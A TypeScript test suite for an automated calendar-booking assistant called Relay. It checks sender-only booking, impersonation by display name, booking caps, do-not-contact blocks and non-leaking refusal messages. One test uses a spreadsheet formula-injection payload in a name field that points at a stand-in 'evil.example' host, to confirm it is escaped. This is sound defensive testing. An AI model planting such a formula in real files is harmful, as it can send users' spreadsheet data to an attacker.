// Booking from a reply: the guest is always the sender, one call per person, and a call can only be changed
// by the person it is with. Runs against the fake calendar server; no network.
import './env.ts';
import { USER, fake, resetFake, seed, writes } from './calendar-fake.ts';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import * as act from '../src/actions.ts';
import * as cal from '../src/calendar/book.ts';
import { riyadhInstant as R } from '../src/calendar/slots.ts';
import { HOME_DIR, riyadhStamp } from '../src/config.ts';
import { writeMode } from '../src/control.ts';
import { rewriteCsvRow, splitRecords } from '../src/csv.ts';
import { addEvent, readEvents, type RelayEvent } from '../src/events.ts';
import { RUNNING, STAGE, read, setControl, write } from './env.ts';

const NOW = R(2026, 12, 21, 9, 0); // Monday 09:00 Riyadh, the calendar's clock in these tests
const TODAY = riyadhStamp(new Date()).slice(0, 10); // the real date: what Relay writes into bookings.csv
const LINK = 'https://meet.google.com/aaa-bbbb-ccc';
const HEADER = 'person,organisation,segment,date_riyadh,time_riyadh,their_timezone,meeting_link,official_email,booked_on,notes\n';
const OMAR_ROW = 'Omar Haddad,Firm,A,2026-12-23,11:00,11:00 Riyadh,https://meet.google.com/abc-defg-hij,omar@firm.example.com,2026-12-20,"Agreed by email, ""mornings are best"""\n';
const OTHER_ROW = 'Lina Other,"Other, Inc",B,2026-12-24,15:00,,https://meet.google.com/xyz-xyzx-xyz,lina@other.example.com,2026-12-20,\n';

write('queue/send-queue.csv', 'qno,organisation,person,email,segment,subject,body,source_file\n1,Firm,Omar Haddad,omar@firm.example.com,A,KFUPM student research,"Dear Omar, a short question.",list.csv\n2,New Co,Sara New,sara@newco.example.com,A,KFUPM student research,"Dear Sara, a short question.",list.csv\n3,Nameless Co,,noname@nameless.example.com,A,KFUPM student research,"Hello, a short question.",list.csv\n4,Other Co,,second@otherco.example.com,A,KFUPM student research,"Hello, a short question.",list.csv\n5,Firm C,Walid Witness,witness@example.org,D,KFUPM student research,"Hello.",list.csv\n');
write('queue/sent-log.csv', 'qno,email,result,time_riyadh,note\n');

const event = (line: string[]) => ['BEGIN:VCALENDAR', 'VERSION:2.0', 'BEGIN:VEVENT', ...line, 'END:VEVENT', 'END:VCALENDAR', ''].join('\r\n');
const call = (uid: string, name: string, start: string, end: string, guest?: string) =>
  event([`UID:${uid}`, `DTSTART:${start}`, `DTEND:${end}`, `SUMMARY:Interview: ${name}`, `ORGANIZER:mailto:${USER}`, ...(guest ? [`ATTENDEE;PARTSTAT=ACCEPTED:mailto:${guest}`] : []), 'X-GOOGLE-CONFERENCE:https://meet.google.com/abc-defg-hij', 'SEQUENCE:0']);

let n = 0;
function reply(o: Partial<RelayEvent> = {}): string {
  n++;
  const id = `e-${String(n).padStart(8, '0')}`;
  addEvent({ id, at: new Date().toISOString(), channel: 'gmail', kind: 'reply', from: 'sara@newco.example.com', name: 'Sara New', subject: 'Re: KFUPM student research', threadId: `18${n}`, uid: n, messageId: `<${n}@x>`, receivedAt: new Date().toISOString(), reason: 'test', inThread: true, state: 'new', ...o });
  return id;
}

const GENERIC = 'No calendar action for this person: the founder has to agree this one, and was told why. Do not offer or confirm a time; say you will come back with times.';
const PAUSED = RUNNING.replace('Autopilot: RUNNING', 'Autopilot: PAUSED');
const LEDGER = path.join(HOME_DIR, 'booked.jsonl');

const notes = () => {
  try {
    return fs.readFileSync(path.join(HOME_DIR, 'notes.jsonl'), 'utf8');
  } catch {
    return '';
  }
};

async function asWake<T>(id: string, fn: () => Promise<T>): Promise<T> {
  process.env.RELAY_WAKE = '1';
  process.env.RELAY_WAKE_EVENTS = id;
  try {
    return await fn();
  } finally {
    delete process.env.RELAY_WAKE;
    delete process.env.RELAY_WAKE_EVENTS;
  }
}

test.beforeEach(() => {
  resetFake();
  cal.clock.now = () => NOW;
  cal.clock.sleep = async () => {};
  write('bookings.csv', HEADER + OMAR_ROW + OTHER_ROW);
  fs.rmSync(cal.POOL_FILE, { force: true });
  fs.rmSync(path.join(HOME_DIR, 'booked.jsonl'), { force: true, recursive: true });
  fs.rmSync(path.join(HOME_DIR, 'booked.jsonl.missing'), { force: true });
  setControl(RUNNING);
  writeMode('watch');
  // A booking reads the thread first. Here it holds the one message the event was made for.
  act.seams.readThread = async (threadId) => {
    const e = readEvents().filter((x) => x.threadId === threadId).at(-1) as RelayEvent;
    return [{ uid: 1, direction: 'in', fromName: e.name, fromAddress: e.from, replyTo: null, to: [USER], cc: [], date: e.at, subject: e.subject, messageId: e.messageId, references: [], text: 'That time works.', automatic: false }];
  };
});

test('in watch mode a booking changes nothing on the calendar or in bookings.csv, and says so', async () => {
  await cal.poolAdd([LINK]);
  const id = reply();
  const r = await asWake(id, () => act.calendarBook(id, '2026-12-28 16:00'));
  assert.equal(r.booked, false);
  assert.match(String((r as { watchMode?: string }).watchMode), /Nothing was booked \(watch mode\).*guest sara@newco\.example\.com/);
  assert.equal(writes().length, 0);
  assert.equal(read('bookings.csv'), HEADER + OMAR_ROW + OTHER_ROW);
  assert.equal(cal.poolStatus().free, 1);
});

test('live: the call is created for the sender only, recorded in bookings.csv, and the founder is told', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  const id = reply();
  const r = await asWake(id, () => act.calendarBook(id, '2026-12-28 16:00'));
  assert.equal(r.booked, true);
  assert.equal(r.meetLink, LINK);
  const put = writes().filter((w) => w.method === 'PUT');
  assert.equal(put.length, 1);
  const body = String(put[0]?.body);
  assert.match(body, /SUMMARY:Interview: Sara New/);
  assert.equal((body.match(/^ATTENDEE/gm) ?? []).length, 1);
  assert.match(body, /mailto:sara@newco\.example\.com/);
  const rows = splitRecords(read('bookings.csv'));
  assert.equal(rows.length, 4);
  assert.ok((rows[3] as string).startsWith(`Sara New,New Co,,2026-12-28,16:00,,https://meet.google.com/aaa-bbbb-ccc,sara@newco.example.com,${TODAY},`), rows[3]);
  assert.match(notes(), /Booked: Sara New, Mon 28 Dec 16:00 Riyadh/);

  // The same time again is the same booking; another time is refused: one call per person.
  const again = await asWake(id, () => act.calendarBook(id, '2026-12-28 16:00'));
  assert.equal((again as { already?: boolean }).already, true);
  await assert.rejects(asWake(id, () => act.calendarBook(id, '2026-12-29 16:00')), /already has a call on Mon 28 Dec 16:00.*calendar_move/);
  assert.equal(writes().filter((w) => w.method === 'PUT').length, 1);
  assert.equal(splitRecords(read('bookings.csv')).length, 4);
});

test('a wake cannot book for a new sender or for a KFUPM thread: the founder is told instead', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  const stranger = reply({ from: 'who@unknown.example.com', name: 'Who', inThread: false });
  await assert.rejects(asWake(stranger, () => act.calendarBook(stranger, '2026-12-28 16:00')), { code: 'needs_founder' });
  // Replying inside an outreach thread from an address the founder never emailed is not enough either.
  const alias = reply({ from: 'alias1@newco.example.com', name: 'Sara New' });
  await assert.rejects(asWake(alias, () => act.calendarBook(alias, '2026-12-28 16:00')), { code: 'needs_founder' });
  assert.match(notes(), /alias1@newco\.example\.com wants a call time, and that address is not in your outreach lists or sent logs/);
  const kfupm = reply({ channel: 'kfupm' });
  await assert.rejects(asWake(kfupm, () => act.calendarBook(kfupm, '2026-12-28 16:00')), { code: 'needs_founder' });
  assert.match(notes(), /their thread is in the KFUPM mailbox/);
  assert.equal(writes().length, 0);
  assert.match(notes(), /who@unknown\.example\.com wants a call time/);
  // An event that is not this run's is refused before anything is read.
  await assert.rejects(asWake('e-99999999', () => act.calendarBook(stranger, '2026-12-28 16:00')), /not one of the events/);
});

test('a refusal in a wake says the founder is not free, not when or on which calendar', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  seed(USER, 'dentist.ics', event(['UID:dentist', 'DTSTART:20261228T130000Z', 'DTEND:20261228T133000Z', 'SUMMARY:Private dentist appointment']));
  const id = reply();
  const err = await asWake(id, () => act.calendarBook(id, '2026-12-28 16:30')).then(
    () => null,
    (e: Error) => e,
  );
  assert.match(String(err?.message), /The founder is not free then/);
  assert.doesNotMatch(String(err?.message), /16:00|primary|dentist/);
  // Outside a wake (the founder's own session) the reason is given in full.
  await assert.rejects(act.calendarBook(id, '2026-12-28 16:30'), /busy 16:00-16:30 Riyadh \(primary\)/);
});

test('only the person a call is with can move or cancel it, even with a copied display name', async () => {
  writeMode('live');
  seed(USER, 'omar.ics', call('omar-1@google.com', 'Omar Haddad', '20261223T080000Z', '20261223T083000Z', 'omar@firm.example.com'));
  // Someone else writes with Omar's name as their display name.
  const fakeOmar = reply({ from: 'sara@newco.example.com', name: 'Omar Haddad' });
  await assert.rejects(asWake(fakeOmar, () => act.calendarCancel(fakeOmar)), /No upcoming call has this person's address/);
  await assert.rejects(asWake(fakeOmar, () => act.calendarMove(fakeOmar, '2026-12-29 16:00')), /No upcoming call has this person's address/);
  assert.equal(writes().length, 0);

  // Omar moves it: the event moves and the bookings.csv row follows, other rows untouched byte for byte.
  const omar = reply({ from: 'omar@firm.example.com', name: 'O. H.' });
  const moved = await asWake(omar, () => act.calendarMove(omar, '2026-12-29 16:00'));
  assert.equal(moved.moved, true);
  assert.equal(writes().filter((w) => w.method === 'PUT').length, 1);
  const rows = splitRecords(read('bookings.csv'));
  assert.match(rows[1] as string, /^Omar Haddad,Firm,A,2026-12-29,16:00,,/);
  assert.ok((rows[1] as string).includes(`""mornings are best"" Moved by Relay on ${TODAY} from 2026-12-23 11:00`), rows[1]);
  assert.equal(rows[2], OTHER_ROW);

  // Then Omar cancels: the event is deleted and the row keeps its history without a date.
  const cancelled = await asWake(omar, () => act.calendarCancel(omar));
  assert.equal(cancelled.cancelled, true);
  assert.equal(writes().filter((w) => w.method === 'DELETE').length, 1);
  assert.match(splitRecords(read('bookings.csv'))[1] as string, /^Omar Haddad,Firm,A,,,,.*Cancelled at their request/);
  assert.equal(splitRecords(read('bookings.csv'))[2], OTHER_ROW);
});

test('the witness is the only extra guest, and only on the sender\'s own call', async () => {
  writeMode('live');
  seed(USER, 'omar.ics', call('omar-1@google.com', 'Omar Haddad', '20261223T080000Z', '20261223T083000Z', 'omar@firm.example.com'));
  const omar = reply({ from: 'omar@firm.example.com' });
  const r = await asWake(omar, () => act.calendarWitness(omar));
  assert.equal(r.added, true);
  const body = String(writes()[0]?.body);
  assert.match(body, /mailto:witness@example\.org/);
  assert.equal((body.match(/^ATTENDEE/gm) ?? []).length, 2);
  assert.match(notes(), /Walid Witness was added/);
  const other = reply();
  await assert.rejects(asWake(other, () => act.calendarWitness(other)), /No upcoming call has this person's address/);
});

test('rewriteCsvRow changes one row and refuses when none or several match', () => {
  const file = path.join(STAGE, 'rewrite.csv');
  const text = 'a,b,c\r\n1,"x, ""y""\nline two",z\r\n2,q,z\r\n';
  fs.writeFileSync(file, text);
  assert.equal(rewriteCsvRow(file, (r) => r.c === 'z', (r) => (r.b = 'no')), false);
  assert.equal(rewriteCsvRow(file, (r) => r.a === '9', (r) => (r.b = 'no')), false);
  assert.equal(fs.readFileSync(file, 'utf8'), text);
  assert.equal(rewriteCsvRow(file, (r) => r.a === '2', (r) => (r.b = 'new, value')), true);
  assert.equal(fs.readFileSync(file, 'utf8'), 'a,b,c\r\n1,"x, ""y""\nline two",z\r\n2,"new, value",z\r\n');
});

// ---- More cases ----

test('a display name never finds another person\'s call: no time and no link come back', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  seed(USER, 'omar.ics', call('omar-1@google.com', 'Omar Haddad', '20261223T080000Z', '20261223T083000Z', 'omar@firm.example.com'));
  // An address with no name in the files writes under Omar's name.
  const id = reply({ from: 'noname@nameless.example.com', name: 'Omar Haddad' });
  for (const start of ['2026-12-23 11:00', '2026-12-29 16:00']) {
    const err = await asWake(id, () => act.calendarBook(id, start)).then(
      () => null,
      (e: Error) => e,
    );
    // The wake gets one fixed sentence, the same for every reason: nothing about the calendar is in it.
    assert.equal(String(err?.message), GENERIC);
    assert.doesNotMatch(String(err?.message), /11:00|23 Dec|meet\.google|name/);
  }
  assert.equal(writes().length, 0);
  assert.match(notes(), /noname@nameless\.example\.com wants a call time, and a call under the name \\"Omar Haddad\\"/);
});

test('one thread books for one address, and a day has a cap', async () => {
  writeMode('live');
  await cal.poolAdd([LINK, 'https://meet.google.com/ddd-eeee-fff', 'https://meet.google.com/ggg-hhhh-iii']);
  const first = reply({ from: 'sara@newco.example.com', threadId: 'thread-1' });
  assert.equal((await asWake(first, () => act.calendarBook(first, '2026-12-28 16:00'))).booked, true);
  // Another emailed address replying in the same thread does not get a second call from it.
  const second = reply({ from: 'second@otherco.example.com', name: 'Second', threadId: 'thread-1' });
  await assert.rejects(asWake(second, () => act.calendarBook(second, '2026-12-29 16:00')), { code: 'needs_founder', message: GENERIC });
  assert.match(notes(), /second@otherco\.example\.com wants a call time, and a call was already booked from the same thread for another address/);
  // In its own thread it does, until the daily cap is reached.
  const own = reply({ from: 'second@otherco.example.com', name: 'Second', threadId: 'thread-2' });
  assert.equal((await asWake(own, () => act.calendarBook(own, '2026-12-29 16:00'))).booked, true);
  const ledger = path.join(HOME_DIR, 'booked.jsonl');
  const line = fs.readFileSync(ledger, 'utf8').split('\n').filter(Boolean)[0] as string;
  fs.appendFileSync(ledger, Array.from({ length: 4 }, (_, i) => line.replace(/"uid":"[^"]+"/, `"uid":"pad-${i}"`).replace('thread-1', `pad-${i}`)).join('\n') + '\n');
  const third = reply({ from: 'noname@nameless.example.com', name: 'No Name', threadId: 'thread-3' });
  await assert.rejects(asWake(third, () => act.calendarBook(third, '2026-12-30 16:00')), { code: 'needs_founder', message: GENERIC });
  assert.match(notes(), /noname@nameless\.example\.com wants a call time, and Relay already booked 6 calls in 24 hours, its limit/);
  assert.equal(writes().filter((w) => w.method === 'PUT').length, 2);
});

test('the witness cannot move or cancel a call they were added to', async () => {
  writeMode('live');
  const withWitness = call('omar-1@google.com', 'Omar Haddad', '20261223T080000Z', '20261223T083000Z', 'omar@firm.example.com').replace('X-GOOGLE-CONFERENCE', 'ATTENDEE;PARTSTAT=NEEDS-ACTION:mailto:witness@example.org\r\nX-GOOGLE-CONFERENCE');
  seed(USER, 'omar.ics', withWitness);
  const w = reply({ from: 'witness@example.org', name: 'Walid Witness' });
  await assert.rejects(asWake(w, () => act.calendarCancel(w)), /No upcoming call has this person's address/);
  await assert.rejects(asWake(w, () => act.calendarMove(w, '2026-12-29 16:00')), /No upcoming call has this person's address/);
  assert.equal(writes().length, 0);
  // Omar, the one real guest, still can.
  const omar = reply({ from: 'omar@firm.example.com' });
  assert.equal((await asWake(omar, () => act.calendarMove(omar, '2026-12-29 16:00'))).moved, true);
});

test('a name written like a spreadsheet formula is stored as text in bookings.csv', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  const id = reply({ from: 'noname@nameless.example.com', name: '=HYPERLINK("https://evil.example/"&A1,"open")' });
  await asWake(id, () => act.calendarBook(id, '2026-12-28 16:00'));
  const row = splitRecords(read('bookings.csv')).at(-1) as string;
  assert.ok(row.startsWith(`"'=HYPERLINK(`), row);
});

test('a booking found again after a lost answer still gets its row and its note, once', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  const id = reply();
  // The event is on the calendar (the create went through) but Relay never recorded it.
  const uid = cal.bookingUid('Sara New', '2026-12-28T13:00:00.000Z');
  seed(USER, `${uid}.ics`, call(uid, 'Sara New', '20261228T130000Z', '20261228T133000Z', 'sara@newco.example.com'));
  const before = splitRecords(read('bookings.csv')).length;
  const r = await asWake(id, () => act.calendarBook(id, '2026-12-28 16:00'));
  assert.equal((r as { already?: boolean }).already, true);
  assert.equal(splitRecords(read('bookings.csv')).length, before + 1);
  await asWake(id, () => act.calendarBook(id, '2026-12-28 16:00'));
  assert.equal(splitRecords(read('bookings.csv')).length, before + 1);
  assert.equal(writes().length, 0);
});

test('in a wake an unreadable calendar is reported without naming a calendar', async () => {
  fake.failReport.add(USER);
  const id = reply();
  const err = await asWake(id, () => act.calendarFree()).then(
    () => null,
    (e: Error) => e,
  );
  assert.equal(String(err?.message), 'The calendar cannot be read right now. Offer or confirm no time.');
  await assert.rejects(act.calendarFree(), /Cannot read the primary calendar/);
});

// ---- More cases ----

test('an answer Relay sent to an address does not make it an address the founder emailed', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  const alias = reply({ from: 'alias2@attacker.example', name: 'Sara New' });
  await assert.rejects(asWake(alias, () => act.calendarBook(alias, '2026-12-28 16:00')), { code: 'needs_founder' });
  // Relay answers the thread: the Gmail sent index now holds the alias, as it does for every reply that goes out.
  const { recordOwnSend, loadSentIndex } = await import('../src/gmail/imap.ts');
  recordOwnSend({ to: 'alias2@attacker.example', recipients: 2, subject: 'Re: KFUPM student research' });
  assert.ok(loadSentIndex().sentTo['alias2@attacker.example']);
  await assert.rejects(asWake(alias, () => act.calendarBook(alias, '2026-12-28 16:00')), { code: 'needs_founder' });
  assert.equal(writes().length, 0);
});

test('in watch mode, and while the dashboard holds Relay, a call found already there changes no project file', async () => {
  await cal.poolAdd([LINK]);
  const sara = reply();
  const uid = cal.bookingUid('Sara New', '2026-12-28T13:00:00.000Z');
  seed(USER, `${uid}.ics`, call(uid, 'Sara New', '20261228T130000Z', '20261228T133000Z', 'sara@newco.example.com'));
  // Omar's call was moved by the founder in Google Calendar; bookings.csv still has the old time.
  seed(USER, 'omar.ics', call('omar-1@google.com', 'Omar Haddad', '20261229T130000Z', '20261229T133000Z', 'omar@firm.example.com'));
  const omar = reply({ from: 'omar@firm.example.com', name: 'Omar Haddad' });
  const before = read('bookings.csv');
  const tryBoth = async () => {
    const b = await asWake(sara, () => act.calendarBook(sara, '2026-12-28 16:00'));
    assert.equal((b as { already?: boolean }).already, true);
    const m = await asWake(omar, () => act.calendarMove(omar, '2026-12-29 16:00'));
    assert.equal((m as { already?: boolean }).already, true);
  };
  await tryBoth(); // watch mode
  assert.equal(read('bookings.csv'), before);
  assert.equal(fs.existsSync(LEDGER), false);
  writeMode('live');
  setControl(PAUSED);
  await tryBoth(); // live, but paused from the dashboard
  assert.equal(read('bookings.csv'), before);
  assert.equal(fs.existsSync(LEDGER), false);
  assert.equal(writes().length, 0);
  setControl(RUNNING);
  await tryBoth(); // live and running: now the file is brought in line
  const rows = splitRecords(read('bookings.csv'));
  assert.ok(rows.some((r) => r.includes('sara@newco.example.com') && r.includes('2026-12-28')));
  assert.ok(rows.some((r) => r.includes('omar@firm.example.com') && r.includes('2026-12-29,16:00')));
  assert.equal(writes().length, 0);
});

test('a damaged booking record stops a wake\'s booking instead of switching the limits off', async () => {
  writeMode('live');
  await cal.poolAdd([LINK, 'https://meet.google.com/ddd-eeee-fff']);
  const first = reply({ from: 'sara@newco.example.com', threadId: 'thread-9' });
  assert.equal((await asWake(first, () => act.calendarBook(first, '2026-12-28 16:00'))).booked, true);
  assert.equal(fs.readFileSync(LEDGER, 'utf8').split('\n').filter(Boolean).length, 1); // written with the calendar's lock held
  for (const torn of ['{"at":"2026-12-21T0', JSON.stringify({ at: 'not a date', event: 'e', thread: 't', guest: 'g', uid: 'u', start: '' })]) {
    const good = fs.readFileSync(LEDGER, 'utf8');
    fs.appendFileSync(LEDGER, torn + '\n');
    // With the record whole this second address in the same thread is refused by the thread rule; with a torn
    // line it must still be refused, not let through.
    const second = reply({ from: 'second@otherco.example.com', name: 'Second', threadId: 'thread-9' });
    await assert.rejects(asWake(second, () => act.calendarBook(second, '2026-12-29 16:00')), { code: 'needs_founder', message: GENERIC });
    assert.match(notes(), /Relay's record of its own bookings .* has a part it cannot read/);
    fs.writeFileSync(LEDGER, good);
  }
  assert.equal(writes().filter((w) => w.method === 'PUT').length, 1);
});

test('an entry that involves the sender in any other way stops a second call beside it', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  const sara = reply();
  // With a second guest: not "her" call to see or move, and no second call is made beside it.
  seed(USER, 'two.ics', call('two-1@google.com', 'Sara and colleague', '20261223T080000Z', '20261223T083000Z', 'sara@newco.example.com').replace('X-GOOGLE-CONFERENCE', 'ATTENDEE;PARTSTAT=NEEDS-ACTION:mailto:colleague@newco.example.com\r\nX-GOOGLE-CONFERENCE'));
  await assert.rejects(asWake(sara, () => act.calendarBook(sara, '2026-12-28 16:00')), { code: 'needs_founder', message: GENERIC });
  await assert.rejects(asWake(sara, () => act.calendarMove(sara, '2026-12-29 16:00')), /No upcoming call has this person's address/);
  assert.match(notes(), /sara@newco\.example\.com wants a call time, and a calendar entry with the interview title already involves that address/);
  // An invitation she sent herself under the same title: the same.
  resetFake();
  seed(USER, 'hers.ics', event(['UID:hers-1@x', 'DTSTART:20261223T080000Z', 'DTEND:20261223T083000Z', 'SUMMARY:Interview: Sara New', 'ORGANIZER:mailto:sara@newco.example.com', `ATTENDEE:mailto:${USER}`]));
  const again = reply();
  await assert.rejects(asWake(again, () => act.calendarBook(again, '2026-12-28 16:00')), { code: 'needs_founder', message: GENERIC });
  assert.equal(writes().length, 0);
});

// ---- More cases ----

test('a call that could not be written to Relay\'s record stops further bookings until the record is whole', async () => {
  writeMode('live');
  await cal.poolAdd([LINK, 'https://meet.google.com/ddd-eeee-fff']);
  const first = reply({ from: 'sara@newco.example.com', threadId: 'thread-20' });
  // The record can be read but not written.
  fs.writeFileSync(LEDGER, '', { mode: 0o444 });
  try {
    const r = await asWake(first, () => act.calendarBook(first, '2026-12-28 16:00'));
    assert.equal(r.booked, true); // the call is on the calendar; the booking itself does not fail
    assert.match(notes(), /Relay could not write its own record of the call booked for sara@newco\.example\.com/);
    assert.equal(fs.existsSync(`${LEDGER}.missing`), true);
  } finally {
    fs.chmodSync(LEDGER, 0o600);
  }
  // The record now reads as empty, but it is known to be short one call: nothing more is booked from replies.
  const second = reply({ from: 'second@otherco.example.com', name: 'Second', threadId: 'thread-21' });
  await assert.rejects(asWake(second, () => act.calendarBook(second, '2026-12-29 16:00')), { code: 'needs_founder', message: GENERIC });
  // The same person asking again writes the missing line, and the record is whole again.
  const again = await asWake(first, () => act.calendarBook(first, '2026-12-28 16:00'));
  assert.equal((again as { already?: boolean }).already, true);
  assert.equal(fs.existsSync(`${LEDGER}.missing`), false);
  assert.equal(fs.readFileSync(LEDGER, 'utf8').split('\n').filter(Boolean).length, 1);
  assert.equal((await asWake(second, () => act.calendarBook(second, '2026-12-29 16:00'))).booked, true);
  assert.equal(writes().filter((w) => w.method === 'PUT').length, 2);
});

// ---- Do not contact ----

test('a reply from someone marked "do not contact" books nothing, even with the address in the lists', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  write('email-sent-day1.csv', 'no,person,organisation,email,result,time_riyadh,note\n1,Sara New,New Co,sara@newco.example.com,do_not_contact,2026-12-20 10:00,\n');
  try {
    const id = reply();
    await assert.rejects(asWake(id, () => act.calendarBook(id, '2026-12-28 16:00')), { code: 'needs_founder', message: GENERIC });
    assert.match(notes(), /Sara New \(sara@newco\.example\.com\) wants a call time, and you marked them \\"do not contact\\"/);
    assert.equal(writes().length, 0);
  } finally {
    fs.rmSync(path.join(STAGE, 'email-sent-day1.csv'), { force: true });
  }
});

// The calendar is checked outside a wake too.
test('no calendar change for a blocked person from any caller: not a booking, a move, a cancellation or a witness', async () => {
  writeMode('live');
  await cal.poolAdd([LINK]);
  seed(USER, 'omar.ics', call('omar-1@google.com', 'Omar Haddad', '20261223T080000Z', '20261223T083000Z', 'omar@firm.example.com'));
  seed(USER, 'lina.ics', call('lina-1@google.com', 'Lina Other', '20261224T120000Z', '20261224T123000Z', 'lina@other.example.com'));
  write('email-sent-day1.csv', 'no,person,organisation,email,result,time_riyadh,note\n1,Omar Haddad,Firm,omar@firm.example.com,do_not_contact,2026-12-20 10:00,\n2,Sara New,New Co,sara@newco.example.com,DO NOT CONTACT,2026-12-20 10:00,\n');
  try {
    // A session's tool or the command line, outside any wake.
    await assert.rejects(cal.book({ name: 'Sara New', start: '2026-12-28 16:00', guestEmail: 'sara@newco.example.com' }), { code: 'do_not_contact' });
    await assert.rejects(cal.book({ name: 'Somebody', start: '2026-12-28 16:00', guestEmail: 'Sara@NewCo.example.com' }), { code: 'do_not_contact' });
    await assert.rejects(cal.book({ name: 'New, Sara', start: '2026-12-28 16:00' }), { code: 'do_not_contact' });
    await assert.rejects(cal.move({ uid: 'omar-1@google.com' }, '2026-12-29 16:00'), { code: 'do_not_contact' });
    await assert.rejects(cal.cancel({ uid: 'omar-1@google.com' }), { code: 'do_not_contact' });
    await assert.rejects(cal.addWitness({ uid: 'omar-1@google.com' }), { code: 'do_not_contact' });
    await assert.rejects(cal.addGuest({ uid: 'lina-1@google.com' }, 'sara@newco.example.com'), { code: 'do_not_contact' });
    const id = reply({ from: 'omar@firm.example.com', name: 'Omar Haddad' });
    await assert.rejects(act.calendarBook(id, '2026-12-28 16:00'), { code: 'do_not_contact' });
    await assert.rejects(act.calendarMove(id, '2026-12-29 16:00'), { code: 'do_not_contact' });
    await assert.rejects(act.calendarCancel(id), { code: 'do_not_contact' });
    await assert.rejects(act.calendarWitness(id), { code: 'do_not_contact' });
    // The same in watch mode: not even a "would" answer.
    writeMode('watch');
    await assert.rejects(cal.move({ uid: 'omar-1@google.com' }, '2026-12-29 16:00'), { code: 'do_not_contact' });
    await assert.rejects(cal.book({ name: 'Sara New', start: '2026-12-28 16:00', guestEmail: 'sara@newco.example.com' }), { code: 'do_not_contact' });
    assert.equal(writes().length, 0);
    // Someone who is not blocked is served as before.
    writeMode('live');
    const moved = await cal.move({ uid: 'lina-1@google.com' }, '2026-12-29 16:00');
    assert.ok(!('would' in moved));
    assert.equal(writes().filter((w) => w.method === 'PUT').length, 1);
  } finally {
    fs.rmSync(path.join(STAGE, 'email-sent-day1.csv'), { force: true });
  }
});
